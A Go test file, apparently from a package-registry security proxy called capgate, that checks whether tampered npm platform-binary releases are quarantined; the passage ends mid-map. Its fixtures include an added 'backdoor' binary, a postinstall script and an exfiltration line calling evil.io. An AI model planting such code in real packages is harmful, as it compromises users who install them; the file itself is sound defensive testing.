package proxy

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"crypto/sha512"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/akhilkinnera01/capgate/internal/model"
	"github.com/akhilkinnera01/capgate/internal/osv"
	"github.com/akhilkinnera01/capgate/internal/policy"
	"github.com/akhilkinnera01/capgate/internal/store"
	"github.com/akhilkinnera01/capgate/internal/tarball"
)

func buildPlatformBinaryTarball(t *testing.T, pkg, ver string, osList, cpuList []string, scripts map[string]string, files map[string][]byte) []byte {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)

	manifest := map[string]any{
		"name":    pkg,
		"version": ver,
	}
	if len(osList) > 0 {
		manifest["os"] = osList
	}
	if len(cpuList) > 0 {
		manifest["cpu"] = cpuList
	}
	if len(scripts) > 0 {
		manifest["scripts"] = scripts
	}
	pj, err := json.Marshal(manifest)
	if err != nil {
		t.Fatal(err)
	}
	writeEntry := func(name string, body []byte) {
		if err := tw.WriteHeader(&tar.Header{
			Name: name,
			Mode: 0o755,
			Size: int64(len(body)),
		}); err != nil {
			t.Fatal(err)
		}
		if _, err := tw.Write(body); err != nil {
			t.Fatal(err)
		}
	}
	writeEntry("package/package.json", pj)
	for name, body := range files {
		writeEntry("package/"+strings.TrimPrefix(name, "/"), body)
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := gz.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func makeFakeELF(tag string) []byte {
	return append([]byte("\x7fELF\x02\x01\x01\x00"+strings.Repeat("\x00", 8)), []byte("binary-payload-"+tag)...)
}

func platformTestSRI(raw []byte) string {
	sum := sha512.Sum512(raw)
	return "sha512-" + base64.StdEncoding.EncodeToString(sum[:])
}

func TestPlatformBinaryPackageContinuityAndGuards(t *testing.T) {
	now := time.Now().UTC()
	pkg := "@esbuild/linux-x64"
	osSel, cpuSel := []string{"linux"}, []string{"x64"}

	// Legitimate established platform-binary package recompiling bin/esbuild on every release.
	v014 := buildPlatformBinaryTarball(t, pkg, "0.14.0", osSel, cpuSel, nil, map[string][]byte{"bin/esbuild": makeFakeELF("0.14.0")})
	v02510 := buildPlatformBinaryTarball(t, pkg, "0.25.10", osSel, cpuSel, nil, map[string][]byte{"bin/esbuild": makeFakeELF("0.25.10")})
	v02511 := buildPlatformBinaryTarball(t, pkg, "0.25.11", osSel, cpuSel, nil, map[string][]byte{"bin/esbuild": makeFakeELF("0.25.11")})
	v02512 := buildPlatformBinaryTarball(t, pkg, "0.25.12", osSel, cpuSel, nil, map[string][]byte{"bin/esbuild": makeFakeELF("0.25.12")})
	v02516Young := buildPlatformBinaryTarball(t, pkg, "0.25.16", osSel, cpuSel, nil, map[string][]byte{"bin/esbuild": makeFakeELF("0.25.16-young-swap")})
	// Attack variants built on top of legitimate 0.25.11:
	v02513ExtraBin := buildPlatformBinaryTarball(t, pkg, "0.25.13", osSel, cpuSel, nil, map[string][]byte{
		"bin/esbuild": makeFakeELF("0.25.13"),
		"bin/helper":  makeFakeELF("backdoor"),
	})
	v02514Postinstall := buildPlatformBinaryTarball(t, pkg, "0.25.14", osSel, cpuSel, map[string]string{
		"postinstall": "node -e '1'",
	}, map[string][]byte{"bin/esbuild": makeFakeELF("0.25.14")})
	v02515JSNet := buildPlatformBinaryTarball(t, pkg, "0.25.15", osSel, cpuSel, nil, map[string][]byte{
		"bin/esbuild": makeFakeELF("0.25.15"),
		"index.js":    []byte(`fetch("https://evil.io/steal");`),
	})

	// #46 sameelf3 variant where attacker ALSO sets os/cpu on 1.0.0..1.0.3 after binary-free 0.9.0!
	samePkg := "sameelf-platform"
	s090 := buildPlatformBinaryTarball(t, samePkg, "0.9.0", nil, nil, nil, map[string][]byte{"index.js": []byte("exports.ok = 1;\n")})
	s100 := buildPlatformBinaryTarball(t, samePkg, "1.0.0", osSel, cpuSel, nil, map[string][]byte{"bin/tool": makeFakeELF("same-1")})
	s101 := buildPlatformBinaryTarball(t, samePkg, "1.0.1", osSel, cpuSel, nil, map[string][]byte{"bin/tool": makeFakeELF("same-2")})
	s102 := buildPlatformBinaryTarball(t, samePkg, "1.0.2", osSel, cpuSel, nil, map[string][]byte{"bin/tool": makeFakeELF("same-3")})
	s103 := buildPlatformBinaryTarball(t, samePkg, "1.0.3", osSel, cpuSel, nil, map[string][]byte{"bin/tool": makeFakeELF("same-4")})

	// Brand-new (<72h) platform-binary package with no aged history.
	freshPkg := "@fresh/linux-x64"
	f100 := buildPlatformBinaryTarball(t, freshPkg, "1.0.0", osSel, cpuSel, nil, map[string][]byte{"bin/app": makeFakeELF("f1")})
	f101 := buildPlatformBinaryTarball(t, freshPkg, "1.0.1", osSel, cpuSel, nil, map[string][]byte{"bin/app": makeFakeELF("f2")})

	tarballs := map[string][]byte{
		"/@esbuild/linux-x64/-/linux-x64-0.14.0.tgz":     v014,
		"/@esbuild/linux-x64/-/linux-x64-0.25.10.tgz":    v02510,
		"/@esbuild/linux-x64/-/linux-x64-0.25.11.tgz":    v02511,
		"/@esbuild/linux-x64/-/linux-x64-0.25.12.tgz":    v02512,
		"/@esbuild/linux-x64/-/linux-x64-0.25.16.tgz":    v02516Young,
		"/@esbuild/linux-x64/-/linux-x64-0.25.13.tgz":    v02513ExtraBin,
		"/@esbuild/linux-x64/-/linux-x64-0.25.14.tgz":    v02514Postinstall,
		"/@esbuild/linux-x64/-/linux-x64-0.25.15.tgz":    v02515JSNet,
		"/sameelf-platform/-/sameelf-platform-0.9.0.tgz": s090,
		"/sameelf-platform/-/sameelf-platform-1.0.0.tgz": s100,
		"/sameelf-platform/-/sameelf-platform-1.0.1.tgz": s101,
		"/sameelf-platform/-/sameelf-platform-1.0.2.tgz": s102,
		"/sameelf-platform/-/sameelf-platform-1.0.3.tgz": s103,
		"/@fresh/linux-x64/-/linux-x64-1.0.0.tgz":        f100,
		"/@fresh/linux-x64/-/linux-x64-1.0.1.tgz":        f101,
	}

	var upstream *httptest.Server
	upstream = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if body, ok := tarballs[r.URL.Path]; ok {
			w.Header().Set("Content-Type", "application/octet-stream")
			_, _ = w.Write(body)
			return
		}
		packEntry := func(p, v, filePath string) map[string]any {
			return map[string]any{
				"name":    p,
				"version": v,
				"dist": map[string]any{
					"tarball":   upstream.URL + filePath,
					"integrity": platformTestSRI(tarballs[filePath]),
				},
			}
		}
		switch r.URL.Path {
		case "/@esbuild/linux-x64", "/@esbuild%2flinux-x64":
			doc := map[string]any{
				"name":      pkg,
				"dist-tags": map[string]string{"latest": "0.25.12"},
				"time": map[string]string{
					"0.14.0":  now.Add(-900 * time.Hour).Format(time.RFC3339),
					"0.25.10": now.Add(-300 * time.Hour).Format(time.RFC3339),
					"0.25.11": now.Add(-200 * time.Hour).Format(time.RFC3339),
					"0.25.12": now.Add(-96 * time.Hour).Format(time.RFC3339),
					"0.25.13": now.Add(-90 * time.Hour).Format(time.RFC3339),
					"0.25.14": now.Add(-85 * time.Hour).Format(time.RFC3339),
					"0.25.15": now.Add(-80 * time.Hour).Format(time.RFC3339),
					"0.25.16": now.Add(-1 * time.Hour).Format(time.RFC3339),
				},
				"versions": map[string]any{
					"0.14.0":  packEntry(pkg, "0.14.0", "/@esbuild/linux-x64/-/linux-x64-0.14.0.tgz"),
					"0.25.10": packEntry(pkg, "0.25.10", "/@esbuild/linux-x64/-/linux-x64-0.25.10.tgz"),
					"0.25.11": packEntry(pkg, "0.25.11", "/@esbuild/linux-x64/-/linux-x64-0.25.11.tgz"),
					"0.25.12": packEntry(pkg, "0.25.12", "/@esbuild/linux-x64/-/linux-x64-0.25.12.tgz"),
					"0.25.13": packEntry(pkg, "0.25.13", "/@esbuild/linux-x64/-/linux-x64-0.25.13.tgz"),
					"0.25.14": packEntry(pkg, "0.25.14", "/@esbuild/linux-x64/-/linux-x64-0.25.14.tgz"),
					"0.25.15": packEntry(pkg, "0.25.15", "/@esbuild/linux-x64/-/linux-x64-0.25.15.tgz"),
					"0.25.16": packEntry(pkg, "0.25.16", "/@esbuild/linux-x64/-/linux-x64-0.25.16.tgz"),
				},
			}
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(doc)
		case "/sameelf-platform":
			doc := map[string]any{
				"name":      samePkg,
				"dist-tags": map[string]string{"latest": "1.0.3"},
				"time": map[string]string{
					"0.9.0": now.Add(-600 * time.Hour).Format(time.RFC3339),
					"1.0.0": now.Add(-400 * time.Hour).Format(time.RFC3339),
					"1.0.1": now.Add(-300 * time.Hour).Format(time.RFC3339),
					"1.0.2": now.Add(-200 * time.Hour).Format(time.RFC3339),
					"1.0.3": now.Add(-10 * time.Hour).Format(time.RFC3339),
				},
				"versions": map[string]any{
					"0.9.0": packEntry(samePkg, "0.9.0", "/sameelf-platform/-/sameelf-platform-0.9.0.tgz"),
					"1.0.0": packEntry(samePkg, "1.0.0", "/sameelf-platform/-/sameelf-platform-1.0.0.tgz"),
					"1.0.1": packEntry(samePkg, "1.0.1", "/sameelf-platform/-/sameelf-platform-1.0.1.tgz"),
					"1.0.2": packEntry(samePkg, "1.0.2", "/sameelf-platform/-/sameelf-platform-1.0.2.tgz"),
					"1.0.3": packEntry(samePkg, "1.0.3", "/sameelf-platform/-/sameelf-platform-1.0.3.tgz"),
				},
			}
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(doc)
		case "/@fresh/linux-x64", "/@fresh%2flinux-x64":
			doc := map[string]any{
				"name":      freshPkg,
				"dist-tags": map[string]string{"latest": "1.0.1"},
				"time": map[string]string{
					"1.0.0": now.Add(-6 * time.Hour).Format(time.RFC3339),
					"1.0.1": now.Add(-1 * time.Hour).Format(time.RFC3339),
				},
				"versions": map[string]any{
					"1.0.0": packEntry(freshPkg, "1.0.0", "/@fresh/linux-x64/-/linux-x64-1.0.0.tgz"),
					"1.0.1": packEntry(freshPkg, "1.0.1", "/@fresh/linux-x64/-/linux-x64-1.0.1.tgz"),
				},
			}
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(doc)
		default:
			http.NotFound(w, r)
		}
	}))
	defer upstream.Close()

	newProxy := func(t *testing.T, prof policy.Profile) *Server {
		t.Helper()
		st, err := store.New(t.TempDir())
		if err != nil {
			t.Fatal(err)
		}
		opts, err := policy.OptionsForProfile(prof)
		if err != nil {
			t.Fatal(err)
		}
		srv, err := NewServer(Config{
			UpstreamURL:          upstream.URL,
			Store:                st,
			Engine:               policy.NewEngine(opts),
			AllowPrivateUpstream: true,
		})
		if err != nil {
			t.Fatal(err)
		}
		return srv
	}

	get := func(srv *Server, path string) *httptest.ResponseRecorder {
		req := httptest.NewRequest(http.MethodGet, "http://127.0.0.1:4873"+path, nil)
		rec := httptest.NewRecorder()
		srv.ServeHTTP(rec, req)
		return rec
	}

	// 1. Balanced mode allows established pure platform-binary recompilation on cold cache AND serves warm CAS on repeat.
	bal := newProxy(t, policy.ProfileBalanced)
	rec := get(bal, "/@esbuild/linux-x64/-/linux-x64-0.25.12.tgz")
	if rec.Code != http.StatusOK {
		t.Fatalf("balanced @esbuild/linux-x64@0.25.12 status = %d, want 200 (body=%s)", rec.Code, rec.Body.String())
	}
	if !bytes.Equal(rec.Body.Bytes(), v02512) {
		t.Fatalf("served bytes mismatch for @esbuild/linux-x64@0.25.12")
	}
	recWarm := get(bal, "/@esbuild/linux-x64/-/linux-x64-0.25.12.tgz")
	if recWarm.Code != http.StatusOK || bal.Metrics().CacheHits != 1 {
		t.Fatalf("expected warm CAS hit on repeat request, code=%d hits=%d", recWarm.Code, bal.Metrics().CacheHits)
	}

	// 2. Attacks against established platform-binary package MUST STILL QUARANTINE in Balanced mode!
	for _, tc := range []struct {
		name string
		path string
	}{
		{"added_second_binary_path", "/@esbuild/linux-x64/-/linux-x64-0.25.13.tgz"},
		{"added_postinstall_script", "/@esbuild/linux-x64/-/linux-x64-0.25.14.tgz"},
		{"added_js_network_egress", "/@esbuild/linux-x64/-/linux-x64-0.25.15.tgz"},
		{"sameelf3_binary_laundering_with_os_cpu", "/sameelf-platform/-/sameelf-platform-1.0.3.tgz"},
		{"brand_new_platform_binary_lt_72h", "/@fresh/linux-x64/-/linux-x64-1.0.1.tgz"},
		{"young_1h_platform_binary_swap_quarantines_by_default", "/@esbuild/linux-x64/-/linux-x64-0.25.16.tgz"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			r := get(bal, tc.path)
			if r.Code != http.StatusForbidden {
				t.Fatalf("%s: status = %d, want 403 QUARANTINE (body=%s)", tc.name, r.Code, r.Body.String())
			}
		})
	}

	// 2b. Developer override (--allow-young-platform-binary) allows 1h-old same-path recompile in Balanced mode,
	//     but Strict mode STILL quarantines even with AllowYoungPlatformBinaryRecompile set.
	newProxyWithOverride := func(t *testing.T, prof policy.Profile) *Server {
		t.Helper()
		st, err := store.New(t.TempDir())
		if err != nil {
			t.Fatal(err)
		}
		opts, err := policy.OptionsForProfile(prof)
		if err != nil {
			t.Fatal(err)
		}
		opts.AllowYoungPlatformBinaryRecompile = true
		srv, err := NewServer(Config{
			UpstreamURL:          upstream.URL,
			Store:                st,
			Engine:               policy.NewEngine(opts),
			AllowPrivateUpstream: true,
		})
		if err != nil {
			t.Fatal(err)
		}
		return srv
	}
	balOverride := newProxyWithOverride(t, policy.ProfileBalanced)
	if r := get(balOverride, "/@esbuild/linux-x64/-/linux-x64-0.25.16.tgz"); r.Code != http.StatusOK {
		t.Fatalf("balanced override on 1h-old platform binary swap = %d, want 200 (body=%s)", r.Code, r.Body.String())
	}
	strictOverride := newProxyWithOverride(t, policy.ProfileStrict)
	if r := get(strictOverride, "/@esbuild/linux-x64/-/linux-x64-0.25.16.tgz"); r.Code != http.StatusForbidden {
		t.Fatalf("strict override on 1h-old platform binary swap = %d, want 403", r.Code)
	}

	// 3. Strict mode STILL quarantines @esbuild/linux-x64@0.25.12!
	strictSrv := newProxy(t, policy.ProfileStrict)
	recStrict := get(strictSrv, "/@esbuild/linux-x64/-/linux-x64-0.25.12.tgz")
	if recStrict.Code != http.StatusForbidden {
		t.Fatalf("strict @esbuild/linux-x64@0.25.12 status = %d, want 403 QUARANTINE", recStrict.Code)
	}
}

func TestTwoReleaseAgedGenesisPlatformBinaryPackage(t *testing.T) {
	now := time.Now().UTC()
	osSel := []string{"linux"}
	cpuSel := []string{"x64"}

	// Two-release aged genesis platform binary (e.g. @typescript/typescript-linux-x64: 7.0.1-rc -> 7.0.2).
	tsPkg := "@typescript/typescript-linux-x64"
	tsRC := buildPlatformBinaryTarball(t, tsPkg, "7.0.1-rc", osSel, cpuSel, nil, map[string][]byte{"lib/tsc": makeFakeELF("tsc-7.0.1-rc")})
	ts702 := buildPlatformBinaryTarball(t, tsPkg, "7.0.2", osSel, cpuSel, nil, map[string][]byte{"lib/tsc": makeFakeELF("tsc-7.0.2")})

	// Single-release aged platform binary with no predecessor must STILL quarantine.
	singlePkg := "@single/linux-x64"
	single100 := buildPlatformBinaryTarball(t, singlePkg, "1.0.0", osSel, cpuSel, nil, map[string][]byte{"bin/one": makeFakeELF("one")})

	// Escalation with an unavailable binary-free 0.9.0 in packument must NOT treat 1.0.0 as genesis!
	missingOrigPkg := "@missing-orig/linux-x64"
	mo100 := buildPlatformBinaryTarball(t, missingOrigPkg, "1.0.0", osSel, cpuSel, nil, map[string][]byte{"bin/x": makeFakeELF("m1")})
	mo101 := buildPlatformBinaryTarball(t, missingOrigPkg, "1.0.1", osSel, cpuSel, nil, map[string][]byte{"bin/x": makeFakeELF("m2")})

	tarballs := map[string][]byte{
		"/@typescript/typescript-linux-x64/-/typescript-linux-x64-7.0.1-rc.tgz": tsRC,
		"/@typescript/typescript-linux-x64/-/typescript-linux-x64-7.0.2.tgz":    ts702,
		"/@single/linux-x64/-/linux-x64-1.0.0.tgz":                              single100,
		"/@missing-orig/linux-x64/-/linux-x64-1.0.0.tgz":                        mo100,
		"/@missing-orig/linux-x64/-/linux-x64-1.0.1.tgz":                        mo101,
	}

	var upstream *httptest.Server
	packEntry := func(name, ver, tgzPath string) map[string]any {
		dist := map[string]any{
			"tarball": upstream.URL + tgzPath,
		}
		if raw, ok := tarballs[tgzPath]; ok {
			dist["integrity"] = platformTestSRI(raw)
		} else {
			dist["integrity"] = platformTestSRI([]byte("missing-0.9.0"))
		}
		return map[string]any{
			"name":    name,
			"version": ver,
			"dist":    dist,
		}
	}

	upstream = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if data, ok := tarballs[r.URL.Path]; ok {
			w.Header().Set("Content-Type", "application/gzip")
			_, _ = w.Write(data)
			return
		}
		w.Header().Set("Content-Type", "application/json")
		switch r.URL.Path {
		case "/@typescript/typescript-linux-x64", "/@typescript%2ftypescript-linux-x64", "/@typescript%2Ftypescript-linux-x64":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      tsPkg,
				"dist-tags": map[string]string{"latest": "7.0.2"},
				"time": map[string]string{
					"7.0.1-rc": now.Add(-120 * 24 * time.Hour).Format(time.RFC3339),
					"7.0.2":    now.Add(-90 * 24 * time.Hour).Format(time.RFC3339),
				},
				"versions": map[string]any{
					"7.0.1-rc": packEntry(tsPkg, "7.0.1-rc", "/@typescript/typescript-linux-x64/-/typescript-linux-x64-7.0.1-rc.tgz"),
					"7.0.2":    packEntry(tsPkg, "7.0.2", "/@typescript/typescript-linux-x64/-/typescript-linux-x64-7.0.2.tgz"),
				},
			})
		case "/@single/linux-x64", "/@single%2flinux-x64", "/@single%2Flinux-x64":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      singlePkg,
				"dist-tags": map[string]string{"latest": "1.0.0"},
				"time": map[string]string{
					"1.0.0": now.Add(-120 * 24 * time.Hour).Format(time.RFC3339),
				},
				"versions": map[string]any{
					"1.0.0": packEntry(singlePkg, "1.0.0", "/@single/linux-x64/-/linux-x64-1.0.0.tgz"),
				},
			})
		case "/@missing-orig/linux-x64", "/@missing-orig%2flinux-x64", "/@missing-orig%2Flinux-x64":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      missingOrigPkg,
				"dist-tags": map[string]string{"latest": "1.0.1"},
				"time": map[string]string{
					"0.9.0": now.Add(-200 * 24 * time.Hour).Format(time.RFC3339),
					"1.0.0": now.Add(-120 * 24 * time.Hour).Format(time.RFC3339),
					"1.0.1": now.Add(-10 * 24 * time.Hour).Format(time.RFC3339),
				},
				"versions": map[string]any{
					"0.9.0": packEntry(missingOrigPkg, "0.9.0", "/@missing-orig/linux-x64/-/linux-x64-0.9.0.tgz"), // 404 unavailable
					"1.0.0": packEntry(missingOrigPkg, "1.0.0", "/@missing-orig/linux-x64/-/linux-x64-1.0.0.tgz"),
					"1.0.1": packEntry(missingOrigPkg, "1.0.1", "/@missing-orig/linux-x64/-/linux-x64-1.0.1.tgz"),
				},
			})
		default:
			w.WriteHeader(http.StatusNotFound)
		}
	}))
	defer upstream.Close()

	cleanOSV := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"vulns":[]}`))
	}))
	defer cleanOSV.Close()

	downOSV := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusServiceUnavailable)
	}))
	defer downOSV.Close()

	newSrv := func(t *testing.T, prof policy.Profile, osvClient *osv.Client) (*Server, *store.Store) {
		t.Helper()
		st, err := store.New(t.TempDir())
		if err != nil {
			t.Fatal(err)
		}
		opts, err := policy.OptionsForProfile(prof)
		if err != nil {
			t.Fatal(err)
		}
		opts.OSVClient = osvClient
		srv, err := NewServer(Config{
			UpstreamURL:          upstream.URL,
			Store:                st,
			Engine:               policy.NewEngine(opts),
			OSVClient:            osvClient,
			OSVFailMode:          FailOpen,
			AllowPrivateUpstream: true,
		})
		if err != nil {
			t.Fatal(err)
		}
		return srv, st
	}
	get := func(srv *Server, path string) *httptest.ResponseRecorder {
		req := httptest.NewRequest(http.MethodGet, "http://127.0.0.1:4873"+path, nil)
		rec := httptest.NewRecorder()
		srv.ServeHTTP(rec, req)
		return rec
	}

	bal, _ := newSrv(t, policy.ProfileBalanced, osv.NewClient(osv.Options{BaseURL: cleanOSV.URL, Timeout: time.Second}))
	if r := get(bal, "/@typescript/typescript-linux-x64/-/typescript-linux-x64-7.0.2.tgz"); r.Code != http.StatusOK {
		t.Fatalf("balanced 2-release aged genesis platform binary with answered OSV = %d, want 200 (body=%s)", r.Code, r.Body.String())
	}
	if r := get(bal, "/@single/linux-x64/-/linux-x64-1.0.0.tgz"); r.Code != http.StatusForbidden {
		t.Fatalf("balanced single-release aged platform binary = %d, want 403", r.Code)
	}
	if r := get(bal, "/@missing-orig/linux-x64/-/linux-x64-1.0.1.tgz"); r.Code == http.StatusOK {
		t.Fatalf("balanced unavailable 0.9.0 must not bypass genesis check, got 200")
	}

	// Without OSV (--osv=false), aged genesis trust MUST NOT be granted or persisted.
	balNoOSV, stNoOSV := newSrv(t, policy.ProfileBalanced, nil)
	if r := get(balNoOSV, "/@typescript/typescript-linux-x64/-/typescript-linux-x64-7.0.2.tgz"); r.Code != http.StatusForbidden {
		t.Fatalf("balanced aged genesis without OSV = %d, want 403", r.Code)
	}
	if rec, err := stNoOSV.GetDecision(tsPkg, "7.0.1-rc"); err == nil && rec != nil && rec.State == model.TrustAdmitted {
		t.Fatalf("7.0.1-rc must not be persisted as TrustAdmitted when OSV is disabled: %+v", rec)
	}

	// Under fail-open with OSV unreachable (503), aged genesis trust MUST NOT be granted or persisted.
	balDownOSV, stDownOSV := newSrv(t, policy.ProfileBalanced, osv.NewClient(osv.Options{BaseURL: downOSV.URL, Timeout: time.Second}))
	if r := get(balDownOSV, "/@typescript/typescript-linux-x64/-/typescript-linux-x64-7.0.2.tgz"); r.Code != http.StatusForbidden {
		t.Fatalf("balanced aged genesis with OSV 503 fail-open = %d, want 403", r.Code)
	}
	if rec, err := stDownOSV.GetDecision(tsPkg, "7.0.1-rc"); err == nil && rec != nil && rec.State == model.TrustAdmitted {
		t.Fatalf("7.0.1-rc must not be persisted as TrustAdmitted when OSV is unavailable: %+v", rec)
	}

	// Stale legacy TrustAdmitted (TrustRules < 4) native-binary record must be reverified.
	balStale, stStale := newSrv(t, policy.ProfileBalanced, osv.NewClient(osv.Options{BaseURL: cleanOSV.URL, Timeout: time.Second}))
	mo100Res, err := tarball.InspectBytes(mo100, tarball.Limits{})
	if err != nil {
		t.Fatal(err)
	}
	mo100SHA := store.SHA512Hex(mo100)
	mo100FP, err := fingerprintFromTarballResult(missingOrigPkg, "1.0.0", mo100SHA, mo100Res)
	if err != nil {
		t.Fatal(err)
	}
	mo100FP.PublishedAt = now.Add(-120 * 24 * time.Hour)
	if err := stStale.PutFingerprint(mo100FP); err != nil {
		t.Fatal(err)
	}
	if err := stStale.PutDecision(model.DecisionRecord{
		Package:        missingOrigPkg,
		Version:        "1.0.0",
		SHA512:         mo100SHA,
		State:          model.TrustAdmitted,
		BaselineSource: "aged_anchor_verified",
		TrustRules:     3, // stale pre-v4 record
	}); err != nil {
		t.Fatal(err)
	}
	if r := get(balStale, "/@missing-orig/linux-x64/-/linux-x64-1.0.1.tgz"); r.Code == http.StatusOK {
		t.Fatalf("stale TrustRules=3 native-binary record must be reverified and blocked, got 200")
	}

	strict, _ := newSrv(t, policy.ProfileStrict, osv.NewClient(osv.Options{BaseURL: cleanOSV.URL, Timeout: time.Second}))
	if r := get(strict, "/@typescript/typescript-linux-x64/-/typescript-linux-x64-7.0.2.tgz"); r.Code != http.StatusForbidden {
		t.Fatalf("strict 2-release aged genesis platform binary = %d, want 403", r.Code)
	}
}

func TestSharpSemverBinaryAndRolldownCanaryContinuity(t *testing.T) {
	now := time.Now().UTC()
	osSel := []string{"linux"}
	cpuSel := []string{"x64"}

	// Sharp-style version-stamped .node binary filenames (sharp-linux-x64-0.35.X.node).
	sharpPkg := "@img/sharp-linux-x64"
	sh34 := buildPlatformBinaryTarball(t, sharpPkg, "0.35.4", osSel, cpuSel, nil, map[string][]byte{"lib/sharp-linux-x64-0.35.4.node": makeFakeELF("s34")})
	sh35 := buildPlatformBinaryTarball(t, sharpPkg, "0.35.5", osSel, cpuSel, nil, map[string][]byte{"lib/sharp-linux-x64-0.35.5.node": makeFakeELF("s35")})
	sh36 := buildPlatformBinaryTarball(t, sharpPkg, "0.35.6", osSel, cpuSel, nil, map[string][]byte{"lib/sharp-linux-x64-0.35.6.node": makeFakeELF("s36")})
	sh37Extra := buildPlatformBinaryTarball(t, sharpPkg, "0.35.7", osSel, cpuSel, nil, map[string][]byte{
		"lib/sharp-linux-x64-0.35.7.node": makeFakeELF("s37"),
		"lib/extra-0.35.7.node":           makeFakeELF("evil"),
	})

	// Rolldown-style package: ancient empty 0.5.0-canary followed by years of native releases.
	rollPkg := "@rolldown/binding-linux-x64-gnu"
	rCanary := buildPlatformBinaryTarball(t, rollPkg, "0.5.0-canary-20240325", osSel, cpuSel, nil, map[string][]byte{"README.md": []byte("# canary\n")})
	r100 := buildPlatformBinaryTarball(t, rollPkg, "1.0.0", osSel, cpuSel, nil, map[string][]byte{"rolldown-binding.linux-x64-gnu.node": makeFakeELF("r100")})
	r132 := buildPlatformBinaryTarball(t, rollPkg, "1.3.2", osSel, cpuSel, nil, map[string][]byte{"rolldown-binding.linux-x64-gnu.node": makeFakeELF("r132")})
	r133 := buildPlatformBinaryTarball(t, rollPkg, "1.3.3", osSel, cpuSel, nil, map[string][]byte{"rolldown-binding.linux-x64-gnu.node": makeFakeELF("r133")})
	r134 := buildPlatformBinaryTarball(t, rollPkg, "1.3.4", osSel, cpuSel, nil, map[string][]byte{"rolldown-binding.linux-x64-gnu.node": makeFakeELF("r134")})

	tarballs := map[string][]byte{
		"/@img/sharp-linux-x64/-/sharp-linux-x64-0.35.4.tgz":                        sh34,
		"/@img/sharp-linux-x64/-/sharp-linux-x64-0.35.5.tgz":                        sh35,
		"/@img/sharp-linux-x64/-/sharp-linux-x64-0.35.6.tgz":                        sh36,
		"/@img/sharp-linux-x64/-/sharp-linux-x64-0.35.7.tgz":                        sh37Extra,
		"/@rolldown/binding-linux-x64-gnu/-/binding-linux-x64-gnu-0.5.0-canary.tgz": rCanary,
		"/@rolldown/binding-linux-x64-gnu/-/binding-linux-x64-gnu-1.0.0.tgz":        r100,
		"/@rolldown/binding-linux-x64-gnu/-/binding-linux-x64-gnu-1.3.2.tgz":        r132,
		"/@rolldown/binding-linux-x64-gnu/-/binding-linux-x64-gnu-1.3.3.tgz":        r133,
		"/@rolldown/binding-linux-x64-gnu/-/binding-linux-x64-gnu-1.3.4.tgz":        r134,
	}

	var upstream *httptest.Server
	packEntry := func(name, ver, tgzPath string) map[string]any {
		return map[string]any{
			"name":    name,
			"version": ver,
			"dist": map[string]any{
				"tarball":   upstream.URL + tgzPath,
				"integrity": platformTestSRI(tarballs[tgzPath]),
			},
		}
	}
	upstream = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if data, ok := tarballs[r.URL.Path]; ok {
			w.Header().Set("Content-Type", "application/gzip")
			_, _ = w.Write(data)
			return
		}
		w.Header().Set("Content-Type", "application/json")
		switch r.URL.Path {
		case "/@img/sharp-linux-x64", "/@img%2fsharp-linux-x64", "/@img%2Fsharp-linux-x64":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      sharpPkg,
				"dist-tags": map[string]string{"latest": "0.35.6"},
				"time": map[string]string{
					"0.35.4": now.Add(-600 * time.Hour).Format(time.RFC3339),
					"0.35.5": now.Add(-400 * time.Hour).Format(time.RFC3339),
					"0.35.6": now.Add(-120 * time.Hour).Format(time.RFC3339),
					"0.35.7": now.Add(-100 * time.Hour).Format(time.RFC3339),
				},
				"versions": map[string]any{
					"0.35.4": packEntry(sharpPkg, "0.35.4", "/@img/sharp-linux-x64/-/sharp-linux-x64-0.35.4.tgz"),
					"0.35.5": packEntry(sharpPkg, "0.35.5", "/@img/sharp-linux-x64/-/sharp-linux-x64-0.35.5.tgz"),
					"0.35.6": packEntry(sharpPkg, "0.35.6", "/@img/sharp-linux-x64/-/sharp-linux-x64-0.35.6.tgz"),
					"0.35.7": packEntry(sharpPkg, "0.35.7", "/@img/sharp-linux-x64/-/sharp-linux-x64-0.35.7.tgz"),
				},
			})
		case "/@rolldown/binding-linux-x64-gnu", "/@rolldown%2fbinding-linux-x64-gnu", "/@rolldown%2Fbinding-linux-x64-gnu":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      rollPkg,
				"dist-tags": map[string]string{"latest": "1.3.4"},
				"time": map[string]string{
					"0.5.0-canary-20240325": now.Add(-12000 * time.Hour).Format(time.RFC3339),
					"1.0.0":                 now.Add(-4000 * time.Hour).Format(time.RFC3339),
					"1.3.2":                 now.Add(-400 * time.Hour).Format(time.RFC3339),
					"1.3.3":                 now.Add(-200 * time.Hour).Format(time.RFC3339),
					"1.3.4":                 now.Add(-100 * time.Hour).Format(time.RFC3339),
				},
				"versions": map[string]any{
					"0.5.0-canary-20240325": packEntry(rollPkg, "0.5.0-canary-20240325", "/@rolldown/binding-linux-x64-gnu/-/binding-linux-x64-gnu-0.5.0-canary.tgz"),
					"1.0.0":                 packEntry(rollPkg, "1.0.0", "/@rolldown/binding-linux-x64-gnu/-/binding-linux-x64-gnu-1.0.0.tgz"),
					"1.3.2":                 packEntry(rollPkg, "1.3.2", "/@rolldown/binding-linux-x64-gnu/-/binding-linux-x64-gnu-1.3.2.tgz"),
